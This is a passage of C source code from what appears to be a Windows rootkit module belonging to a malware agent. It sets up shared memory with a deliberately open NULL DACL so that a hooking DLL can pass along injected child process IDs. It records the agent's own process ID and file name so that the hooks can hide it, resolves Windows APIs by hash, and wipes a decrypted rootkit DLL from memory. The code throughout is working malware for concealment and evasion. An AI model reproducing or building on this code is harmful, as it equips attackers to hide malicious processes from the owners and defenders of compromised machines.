    // accessible from processes running at different integrity levels (including
    // child processes injected by the rootkit DLL). The DLL's NtResumeThread
    // hook writes new child PIDs into this ring buffer from arbitrary process
    // contexts, which may have different security tokens. A restrictive DACL
    // would prevent cross-process IPC from working correctly.
    SECURITY_ATTRIBUTES sa;
    SECURITY_DESCRIPTOR sd;
    InitializeSecurityDescriptor(&sd, SECURITY_DESCRIPTOR_REVISION);
    SetSecurityDescriptorDacl(&sd, TRUE, NULL, FALSE);  /* NULL DACL = allow all access */
    sa.nLength = sizeof(sa);
    sa.lpSecurityDescriptor = &sd;
    sa.bInheritHandle = FALSE;

    g_shm_mapping = CreateFileMappingW(
        INVALID_HANDLE_VALUE,
        &sa,
        PAGE_READWRITE,
        0,
        sizeof(RK_SHM),
        shm_wide);

    if (!g_shm_mapping) {
        InterlockedExchange(&g_shm_running, 0);
        return -2;
    }

    g_shm_ptr = (PRK_SHM)MapViewOfFile(
        g_shm_mapping, FILE_MAP_ALL_ACCESS, 0, 0, sizeof(RK_SHM));

    if (!g_shm_ptr) {
        CloseHandle(g_shm_mapping);
        g_shm_mapping = NULL;
        InterlockedExchange(&g_shm_running, 0);
        return -3;
    }

    // Zero-initialize the ring buffer
    memset((void *)g_shm_ptr, 0, sizeof(RK_SHM));

    // Write agent self-info so DLL hooks can dynamically hide us
    g_shm_ptr->hide_pid = GetCurrentProcessId();
    {
        wchar_t path[MAX_PATH];
        GetModuleFileNameW(NULL, path, MAX_PATH);
        wchar_t *name = wcsrchr(path, L'\\');
        name = name ? name + 1 : path;
        wcsncpy(g_shm_ptr->hide_exe_name, name, 259);
        g_shm_ptr->hide_exe_name[259] = L'\0';
    }
#ifdef _DEBUG
    printf("[ROOTKIT] SHM self-info: PID=%lu, exe=%ls\n",
           (unsigned long)g_shm_ptr->hide_pid, g_shm_ptr->hide_exe_name);
#endif

    // Create auto-reset event for signaling
    g_shm_event = CreateEventW(&sa, FALSE, FALSE, evt_wide);
    SecureZeroMemory(shm_wide, sizeof(shm_wide));
    SecureZeroMemory(evt_wide, sizeof(evt_wide));
    if (!g_shm_event) {
        UnmapViewOfFile(g_shm_ptr);
        g_shm_ptr = NULL;
        CloseHandle(g_shm_mapping);
        g_shm_mapping = NULL;
        InterlockedExchange(&g_shm_running, 0);
        return -4;
    }

    // Start the listener thread
    g_shm_thread = CreateThread(NULL, 0, shm_listener_thread_proc, NULL, 0, NULL);
    if (!g_shm_thread) {
        CloseHandle(g_shm_event);
        g_shm_event = NULL;
        UnmapViewOfFile(g_shm_ptr);
        g_shm_ptr = NULL;
        CloseHandle(g_shm_mapping);
        g_shm_mapping = NULL;
        InterlockedExchange(&g_shm_running, 0);
        return -5;
    }

#ifdef _DEBUG
    printf("[ROOTKIT] Shared memory listener started (NtResumeThread IPC)\n");
#endif
    return 0;
}

// ===========================================================================
// rootkit_stop_shm_listener — signal the listener to stop and clean up
// ===========================================================================
void rootkit_stop_shm_listener(void) {
    if (InterlockedCompareExchange(&g_shm_running, 0, 1) != 1) {
        return;
    }

    // Wake the listener so it can see g_shm_running == 0 and exit
    if (g_shm_event) {
        SetEvent(g_shm_event);
    }

    if (g_shm_thread) {
        WaitForSingleObject(g_shm_thread, 3000);
        CloseHandle(g_shm_thread);
        g_shm_thread = NULL;
    }

    if (g_shm_ptr) {
        UnmapViewOfFile(g_shm_ptr);
        g_shm_ptr = NULL;
    }

    if (g_shm_mapping) {
        CloseHandle(g_shm_mapping);
        g_shm_mapping = NULL;
    }

    if (g_shm_event) {
        CloseHandle(g_shm_event);
        g_shm_event = NULL;
    }
}

// ===========================================================================
// rootkit_get_status — format human-readable status string
// ===========================================================================
// ===========================================================================
// rk_wipe_dll — zero and free the decrypted DLL buffer
// ===========================================================================
void rk_wipe_dll(void) {
    if (g_rk_dll_decrypted) {
        SecureZeroMemory(g_rk_dll_decrypted, g_rk_dll_size);
        PFN_VirtualFree pVF = RESOLVE_API(HASH_KERNEL32, HASH_VirtualFree, PFN_VirtualFree);
        if (pVF) pVF(g_rk_dll_decrypted, 0, MEM_RELEASE);
        g_rk_dll_decrypted = NULL;
        g_rk_dll_size = 0;
    }
}

// ===========================================================================
// rootkit_get_status — format human-readable status string
// ===========================================================================
int rootkit_get_status(char *buf, size_t buf_size) {
    if (!buf || buf_size == 0) return -1;

    const char *state = InterlockedCompareExchange(&g_rootkit_active, 0, 0) ? "active" : "inactive";
    const char *monitor = g_monitor_running ? "running" : "stopped";
    const char *shm = g_shm_running ? "running" : "stopped";
    const char *dll_status = g_rk_dll_decrypted ? "decrypted" :
                             (RK_DLL_ENC_SIZE > 0) ? "encrypted (not yet decrypted)" :
                             "placeholder (no DLL)";

    snprintf(buf, buf_size,
             "Status\n"
             "======\n"
             "  State:       %s\n"
             "  DLL:         %s (%u bytes)\n"
             "  SHM:         %s (primary)\n"
             "  Poll:        %s (fallback, 5s)\n"
             "  Count:       %ld\n",
             state,
             dll_status, g_rk_dll_size ? g_rk_dll_size : RK_DLL_ENC_SIZE,
             shm,
             monitor,
             InterlockedCompareExchange(&g_rootkit_injected_count, 0, 0));

    return 0;
}

#endif // _WIN32
